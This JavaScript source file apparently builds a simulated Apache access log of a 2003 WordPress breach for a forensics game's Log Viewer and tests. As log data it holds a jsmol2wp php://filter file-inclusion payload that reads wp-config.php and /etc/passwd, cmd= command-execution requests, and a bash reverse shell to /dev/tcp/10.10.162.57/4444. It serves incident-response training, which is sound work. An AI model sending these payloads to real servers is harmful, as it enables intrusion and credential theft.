/**
 * The `access.log` the Log Viewer reads: Apache "combined" log format, 21 Nov 2003, all times +0700.
 *
 * Built deterministically (seeded PRNG) from the story beats below so it is identical on every load and the
 * tests can assert each beat of Stage 1 Phase B (docs/game-plot.md, steps 4 to 8). When the shared story file
 * exists, `syslog`, `auth.log`, the database rows and the file timestamps should come from these same constants.
 *
 * Who is in the log:
 * - WPScan (10.10.87.141): mass plugin/theme enumeration, the busiest IP, almost all 404. A red herring.
 * - Nikto (10.10.33.9) and a python LFI spray (10.10.5.77): failing scanners, 403/404. The spray also tries
 *   `php://filter` and `/etc/passwd`, and Nikto tries `?cmd=`, so those searches surface noise too.
 * - SemrushBot, Googlebot, bingbot: crawlers. Semrush touches `/wp-login.php` and `/wp-admin/` (false positive).
 * - The attacker (10.10.162.57), 02:10 to 02:41: a jsmol2wp LFI with `php://filter`; wp-config.php comes back as
 *   a 3,412-byte status 200, then /etc/passwd and a server config, failed /phpmyadmin/ and /adminer.php, a read
 *   of hello.php, and a series of `cmd=` requests ending in the reverse shell. Then nothing from that IP.
 * - Total silence from 02:41:58 to 02:57:12 (the shell is open; the malware never appears in this log).
 * - The rogue admin (10.10.201.9), 02:57: `POST /wp-login.php` 302 with no `user-new.php` anywhere in the log,
 *   then saves on `post.php` and `options.php` that change the public pages.
 * - Visitors from 07:20: most pages now 404, the home page and two others serve the injected content.
 */

import { NETWORK, SITE, TIMEZONE, WEB_ATTACK } from '../../story/index.js';

export const LOG_PATH = '/var/log/apache2/access.log';

/** Story constants other fixtures share. The shared story file owns the values (Core Req 14.6). */
export const STORY = Object.freeze({
  date: WEB_ATTACK.date,
  timezone: TIMEZONE,
  site: SITE,
  attackerIp: NETWORK.attackerIp,
  scannerIp: NETWORK.scannerIp,
  rogueAdminIp: NETWORK.rogueAdminIp,
  /** The LFI read of wp-config.php (base64), the response-size anomaly of step 5. */
  wpConfigBytes: WEB_ATTACK.wpConfigBytes,
  lastAttackerRequest: WEB_ATTACK.lastAttackerRequest,
  rogueLogin: WEB_ATTACK.rogueLogin
});

const UA = {
  wpscan: 'WPScan v3.8.24 (https://wpscan.com/wordpress-security-scanner)',
  nikto: test => `Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:${test})`,
  python: 'python-requests/2.31.0',
  semrush: 'Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)',
  google: 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
  bing: 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)',
  attackerBrowser: 'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0',
  attackerCurl: 'curl/7.88.1',
  rogue: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:119.0) Gecko/20100101 Firefox/119.0',
  visitors: [
    'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)',
    'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.0)',
    'Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US; rv:1.5) Gecko/20031007 Firebird/0.7',
    'Mozilla/4.0 (compatible; MSIE 5.5; Windows 98)',
    'Opera/7.21 (Windows NT 5.1; U)  [en]'
  ]
};

const JSMOL = '/wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=';

/** mulberry32: small, fast, deterministic. */
function createRandom(seed) {
  let a = seed >>> 0;
  const next = () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  return {
    next,
    int: (min, max) => min + Math.floor(next() * (max - min + 1)),
    pick: list => list[Math.floor(next() * list.length)]
  };
}

/** 'hh:mm:ss' to seconds since midnight. */
const at = clock => {
  const [h, m, s] = clock.split(':').map(Number);
  return h * 3600 + m * 60 + s;
};
const QUIET_FROM = at(STORY.lastAttackerRequest);
const QUIET_TO = at('02:57:12');
const DEFACED_AT = at('03:02:40');

// Pages of the company site with their normal size, and what each serves after the rogue admin's edits.
const PAGES = [
  { path: '/', bytes: 31840, after: { status: 200, bytes: 6666 } },
  { path: '/about-us/', bytes: 18420, after: { status: 404 } },
  { path: '/services/', bytes: 21075, after: { status: 404 } },
  { path: '/blog/', bytes: 26730, after: { status: 200, bytes: 6702 } },
  { path: '/contact/', bytes: 15910, after: { status: 404 } },
  { path: '/careers/', bytes: 17262, after: { status: 200, bytes: 6688 } },
  { path: '/blog/2003/11/welcome-to-our-new-website/', bytes: 19930, after: { status: 404 } },
  { path: '/blog/2003/10/server-maintenance-notice/', bytes: 18871, after: { status: 404 } },
  { path: '/team/', bytes: 16204, after: { status: 404 } }
];
const ASSETS = [
  ['/wp-content/themes/corporate/style.css', 14236],
  ['/wp-includes/js/jquery/jquery.min.js', 87553],
  ['/wp-content/themes/corporate/js/main.js', 11348],
  ['/wp-content/uploads/2003/09/logo.png', 6081]
];

/** Size of a WordPress-rendered 404 page, or Apache's own 404 for a missing static file. */
function notFoundBytes(path, random) {
  return /\.[a-z0-9]{2,5}($|\?)/i.test(path) ? 274 : 9180 + random.int(0, 60);
}

/** Response for a page at a given time, before or after the defacement. */
function pageResponse(page, t, random) {
  if (t < DEFACED_AT) return { status: 200, bytes: page.bytes + random.int(-40, 40) };
  return page.after.status === 200 ? { status: 200, bytes: page.after.bytes } : { status: 404, bytes: notFoundBytes(page.path, random) };
}

function pluginSlugs(random) {
  const known = ['akismet', 'contact-form-7', 'wordfence', 'jetpack', 'yoast-seo', 'woocommerce', 'elementor', 'wp-super-cache', 'updraftplus', 'all-in-one-seo-pack', 'duplicator', 'wp-file-manager', 'revslider', 'really-simple-ssl', 'classic-editor', 'tinymce-advanced'];
  const prefixes = ['wp', 'easy', 'simple', 'ultimate', 'advanced', 'smart', 'quick', 'super', 'mega', 'pro'];
  const bases = ['gallery', 'seo', 'forms', 'backup', 'cache', 'slider', 'contact', 'social', 'security', 'analytics', 'login', 'events', 'popup', 'table', 'sitemap', 'comments', 'shop', 'video', 'maps', 'newsletter', 'calendar', 'share', 'captcha', 'redirect', 'migration', 'db-manager', 'file-manager', 'lightbox', 'faq', 'widgets', 'import', 'export', 'cron', 'search', 'editor', 'shortcodes', 'menu', 'translate', 'chat', 'downloads'];
  const combos = prefixes.flatMap(p => bases.map(b => `${p}-${b}`));
  for (let i = combos.length - 1; i > 0; i--) {
    const j = Math.floor(random.next() * (i + 1));
    [combos[i], combos[j]] = [combos[j], combos[i]];
  }
  const list = [...known, ...combos.slice(0, 360)];
  list.splice(173, 0, 'jsmol2wp'); // found partway through the run, not first
  return list;
}

function buildEvents() {
  const random = createRandom(0x5e7a05);
  /** @type {Array<{ t: number, seq: number, ip: string, method: string, path: string, status: number, bytes: number, ua: string }>} */
  const events = [];
  let seq = 0;
  const add = (t, ip, method, path, status, bytes, ua) => events.push({ t, seq: seq++, ip, method, path, status, bytes, ua });
  const quiet = t => t > QUIET_FROM && t < QUIET_TO;

  // Crawlers across the whole day, skipping the quiet gap.
  const crawl = (ip, ua, start, end, minGap, maxGap) => {
    for (let t = at(start) + random.int(0, maxGap); t < at(end); t += random.int(minGap, maxGap)) {
      if (quiet(t)) continue;
      if (random.next() < 0.12) add(t, ip, 'GET', '/robots.txt', 200, 412, ua);
      else {
        const page = random.pick(PAGES);
        const res = pageResponse(page, t, random);
        add(t, ip, 'GET', page.path, res.status, res.bytes, ua);
      }
    }
  };
  crawl('66.249.66.1', UA.google, '00:00:00', '13:58:00', 520, 980);
  crawl('157.55.39.120', UA.bing, '00:03:00', '13:58:00', 1200, 2100);

  // SemrushBot burst: pages, tags, search URLs, stale links, plus the login/admin pages (false positive).
  {
    let t = at('00:22:05');
    const tags = ['news', 'company', 'security', 'events', 'hiring', 'products', 'support', 'updates'];
    const stale = ['/old-site/index.html', '/products.html', '/news.asp', '/downloads/', '/en/home/', '/portfolio/', '/wp/'];
    for (let i = 0; i < 112; i++) {
      t += random.int(8, 20);
      const r = random.next();
      if (i === 40) add(t, '185.191.171.33', 'GET', '/wp-login.php', 200, 4917, UA.semrush);
      else if (i === 41) add(t, '185.191.171.33', 'GET', '/wp-admin/', 302, 0, UA.semrush);
      else if (r < 0.45) {
        const page = random.pick(PAGES);
        add(t, '185.191.171.33', 'GET', page.path, 200, page.bytes + random.int(-40, 40), UA.semrush);
      } else if (r < 0.7) add(t, '185.191.171.33', 'GET', `/tag/${random.pick(tags)}/page/${random.int(1, 4)}/`, 200, 22100 + random.int(0, 900), UA.semrush);
      else if (r < 0.85) add(t, '185.191.171.33', 'GET', `/?s=${random.pick(tags)}`, 200, 24300 + random.int(0, 900), UA.semrush);
      else {
        const path = random.pick(stale);
        add(t, '185.191.171.33', 'GET', path, 404, notFoundBytes(path, random), UA.semrush);
      }
    }
  }

  // Python LFI spray: WAF-blocked (403) or hitting scripts that do not exist (404). Includes php://filter noise.
  {
    let t = at('00:52:10');
    const traversals = [
      '/index.php?page=../../../../etc/passwd',
      '/download.php?file=....//....//....//etc/passwd',
      '/view.php?f=php://filter/convert.base64-encode/resource=index.php',
      '/page.php?inc=../../../../../etc/shadow',
      '/index.php?lang=../../../../etc/passwd%00',
      '/?file=php://filter/read=convert.base64-encode/resource=/etc/passwd'
    ];
    for (let i = 0; i < 46; i++) {
      t += random.int(3, 9);
      const path = random.pick(traversals);
      const blocked = random.next() < 0.6;
      add(t, '10.10.5.77', 'GET', path, blocked ? 403 : 404, blocked ? 1046 : notFoundBytes(path, random), UA.python);
    }
  }

  // Nikto: generic probes including a ?cmd= (false positive) and admin tooling, almost all 404/403.
  {
    let t = at('01:14:40');
    const probes = [
      ['/cgi-bin/test.cgi', 404],
      ['/shell.php?cmd=id', 404],
      ['/admin.php', 404],
      ['/phpinfo.php', 404],
      ['/.htaccess', 403],
      ['/server-status', 403],
      ['/cgi-bin/', 403],
      ['/test.php', 404],
      ['/backup.sql', 404],
      ['/config.bak', 404],
      ['/xmlrpc.php', 405],
      ['/wp-config.php~', 404]
    ];
    for (let i = 0; i < 64; i++) {
      t += random.int(2, 6);
      const [path, status] = random.pick(probes);
      add(t, '10.10.33.9', 'GET', path, status, status === 403 ? 1046 : notFoundBytes(path, random), UA.nikto(`00${random.int(1, 9)}`));
    }
  }

  // WPScan: the busiest IP by far. Enumerates plugins (readme.txt) and themes, almost all 404; jsmol2wp is a 200.
  {
    let t = at('01:31:20');
    const slugs = pluginSlugs(random);
    for (const slug of slugs) {
      t += random.int(1, 3);
      const readme = `/wp-content/plugins/${slug}/readme.txt`;
      if (slug === 'jsmol2wp') add(t, STORY.scannerIp, 'GET', readme, 200, 2184, UA.wpscan);
      else if (['akismet', 'contact-form-7', 'classic-editor'].includes(slug)) add(t, STORY.scannerIp, 'GET', readme, 200, 1500 + random.int(0, 900), UA.wpscan);
      else add(t, STORY.scannerIp, 'GET', readme, 404, 274, UA.wpscan);
    }
    const themes = ['twentytwentyone', 'twentytwentytwo', 'twentytwenty', 'twentynineteen', 'astra', 'oceanwp', 'divi', 'corporate', 'generatepress', 'storefront'];
    for (const theme of themes) {
      t += random.int(1, 3);
      const style = `/wp-content/themes/${theme}/style.css`;
      add(t, STORY.scannerIp, 'GET', style, theme === 'corporate' ? 200 : 404, theme === 'corporate' ? 14236 : 274, UA.wpscan);
    }
    for (const user of ['admin', 'administrator', 'editor', 'author', 'webmaster']) {
      t += random.int(1, 3);
      add(t, STORY.scannerIp, 'GET', `/?author=${['admin', 'administrator', 'editor', 'author', 'webmaster'].indexOf(user) + 1}`, user === 'admin' ? 301 : 404, user === 'admin' ? 0 : notFoundBytes('/', random), UA.wpscan);
    }
  }

  // Normal daytime visitors before the attack window.
  {
    const earlyEnd = at('02:09:00');
    for (let t = at('00:05:00'); t < earlyEnd; t += random.int(40, 180)) {
      const ip = `203.0.113.${random.int(2, 250)}`;
      const ua = random.pick(UA.visitors);
      const page = random.pick(PAGES);
      add(t, ip, 'GET', page.path, 200, page.bytes + random.int(-40, 40), ua);
      if (random.next() < 0.6) {
        const [apath, abytes] = random.pick(ASSETS);
        add(t + 1, ip, 'GET', apath, 200, abytes, ua);
      }
    }
  }

  // ---- The attacker, 10.10.162.57 ----
  // Recon: a couple of normal page views, then the readme that confirms jsmol2wp is present.
  add(at('02:10:04'), STORY.attackerIp, 'GET', '/', 200, 31840, UA.attackerBrowser);
  add(at('02:10:22'), STORY.attackerIp, 'GET', '/wp-content/plugins/jsmol2wp/readme.txt', 200, 2184, UA.attackerBrowser);
  add(at('02:11:51'), STORY.attackerIp, 'GET', '/wp-content/plugins/jsmol2wp/php/jsmol.php?call=getRawDataFromDatabase&query=php://filter/resource=index.php', 200, 712, UA.attackerBrowser);

  // The SMOL LFI: wp-config.php base64 out as a 3,412-byte 200 (the size anomaly of step 5).
  add(at('02:13:07'), STORY.attackerIp, 'GET', JSMOL + 'php://filter/convert.base64-encode/resource=../../../../wp-config.php', 200, STORY.wpConfigBytes, UA.attackerCurl);
  // Checking what else leaked.
  add(at('02:14:33'), STORY.attackerIp, 'GET', JSMOL + 'php://filter/convert.base64-encode/resource=../../../../../../etc/passwd', 200, 2048, UA.attackerCurl);
  add(at('02:15:09'), STORY.attackerIp, 'GET', JSMOL + 'php://filter/convert.base64-encode/resource=../../../../wp-config-sample.php', 200, 3004, UA.attackerCurl);
  add(at('02:16:40'), STORY.attackerIp, 'GET', JSMOL + 'php://filter/convert.base64-encode/resource=../../../../../../etc/apache2/apache2.conf', 200, 9218, UA.attackerCurl);
  add(at('02:17:12'), STORY.attackerIp, 'GET', JSMOL + 'php://filter/convert.base64-encode/resource=../../../../../../etc/shadow', 403, 1046, UA.attackerCurl);

  // Hunting for a database UI: both fail (404).
  add(at('02:21:48'), STORY.attackerIp, 'GET', '/phpmyadmin/', 404, 9183, UA.attackerBrowser);
  add(at('02:22:03'), STORY.attackerIp, 'GET', '/phpmyadmin/index.php', 404, 274, UA.attackerBrowser);
  add(at('02:22:30'), STORY.attackerIp, 'GET', '/adminer.php', 404, 274, UA.attackerBrowser);

  // Pivoting through the plugin flaw to the WordPress bundled hello.php, then reading it.
  add(at('02:26:15'), STORY.attackerIp, 'GET', JSMOL + 'php://filter/convert.base64-encode/resource=../../../../wp-content/plugins/hello.php', 200, 988, UA.attackerCurl);
  add(at('02:27:41'), STORY.attackerIp, 'GET', '/wp-content/plugins/hello.php', 200, 324, UA.attackerCurl);

  // The cmd= requests: commands run on the server through the plugin flaw. Flaggable in step 7.
  const cmds = [
    ['02:33:19', 'id', 231],
    ['02:34:02', 'whoami', 193],
    ['02:35:27', 'uname+-a', 342],
    ['02:36:50', 'cat+/etc/passwd', 2048],
    ['02:38:11', 'ls+-la+/var/www/html', 1876],
    ['02:39:44', 'which+python+python3+nc+bash', 268],
    [STORY.lastAttackerRequest, 'bash+-c+%27bash+-i+%3E%26+/dev/tcp/10.10.162.57/4444+0%3E%261%27', 0]
  ];
  for (const [clock, cmd, bytes] of cmds) {
    add(at(clock), STORY.attackerIp, 'GET', `/wp-content/plugins/hello.php?cmd=${cmd}`, 200, bytes, UA.attackerCurl);
  }
  // ...then silence from this IP. The reverse shell is open; the malware does not appear in access.log.

  // ---- The rogue admin, 10.10.201.9, after the quiet gap ----
  add(at('02:57:12'), STORY.rogueAdminIp, 'GET', '/wp-login.php', 200, 4917, UA.rogue);
  add(at(STORY.rogueLogin), STORY.rogueAdminIp, 'POST', '/wp-login.php', 302, 0, UA.rogue);
  add(at('02:57:33'), STORY.rogueAdminIp, 'GET', '/wp-admin/', 200, 28104, UA.rogue);
  add(at('02:58:49'), STORY.rogueAdminIp, 'GET', '/wp-admin/edit.php', 200, 31277, UA.rogue);
  add(at('02:59:26'), STORY.rogueAdminIp, 'GET', '/wp-admin/post.php?post=2&action=edit', 200, 42188, UA.rogue);
  add(at('03:00:55'), STORY.rogueAdminIp, 'POST', '/wp-admin/post.php', 302, 0, UA.rogue);
  add(at('03:01:40'), STORY.rogueAdminIp, 'GET', '/wp-admin/options-general.php', 200, 36551, UA.rogue);
  add(at('03:02:18'), STORY.rogueAdminIp, 'POST', '/wp-admin/options.php', 302, 0, UA.rogue);
  add(at('03:02:39'), STORY.rogueAdminIp, 'GET', '/wp-admin/', 200, 28104, UA.rogue);

  // Daytime visitors after the defacement: most pages 404, the home page and a couple serve injected content.
  {
    for (let t = at('07:20:00'); t < at('13:58:00'); t += random.int(25, 160)) {
      const ip = `198.51.100.${random.int(2, 250)}`;
      const ua = random.pick(UA.visitors);
      const page = random.pick(PAGES);
      const res = pageResponse(page, t, random);
      add(t, ip, 'GET', page.path, res.status, res.bytes, ua);
      if (res.status === 200 && random.next() < 0.5) {
        const [apath, abytes] = random.pick(ASSETS);
        add(t + 1, ip, 'GET', apath, 200, abytes, ua);
      }
    }
  }

  // Stable order: by time, then by the order each was added (keeps same-second bursts readable).
  events.sort((a, b) => a.t - b.t || a.seq - b.seq);
  return events;
}

const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const pad = (n, width = 2) => String(n).padStart(width, '0');

/** Seconds-since-midnight to 'hh:mm:ss'. */
function clockOf(t) {
  return `${pad(Math.floor(t / 3600))}:${pad(Math.floor((t % 3600) / 60))}:${pad(t % 60)}`;
}

/** Apache "combined" timestamp, e.g. 21/Nov/2003:02:13:07 +0700. */
function apacheStamp(t) {
  return `${STORY.date}:${clockOf(t)} ${STORY.timezone}`;
}

/** One raw Apache "combined" log line. */
function rawLine(event) {
  const request = `${event.method} ${event.path} HTTP/1.1`;
  const size = event.bytes === 0 ? '-' : String(event.bytes);
  return `${event.ip} - - [${apacheStamp(event.t)}] "${request}" ${event.status} ${size} "${event.referer ?? '-'}" "${event.ua}"`;
}

const EVENTS = buildEvents();

/**
 * Parsed entries the Log Viewer renders. One per request, in file order (oldest first), each with a 1-based
 * line number, the Apache timestamp string, and the raw line so the detail pane can show it verbatim.
 */
export const ENTRIES = EVENTS.map((event, index) => ({
  line: index + 1,
  timestamp: apacheStamp(event.t),
  clock: clockOf(event.t),
  seconds: event.t,
  ip: event.ip,
  method: event.method,
  path: event.path,
  status: event.status,
  bytes: event.bytes,
  userAgent: event.ua,
  raw: rawLine(event)
}));

/** The whole file as text, exactly as `cat access.log` would print it. */
export const RAW_LOG = ENTRIES.map(entry => entry.raw).join('\n') + '\n';
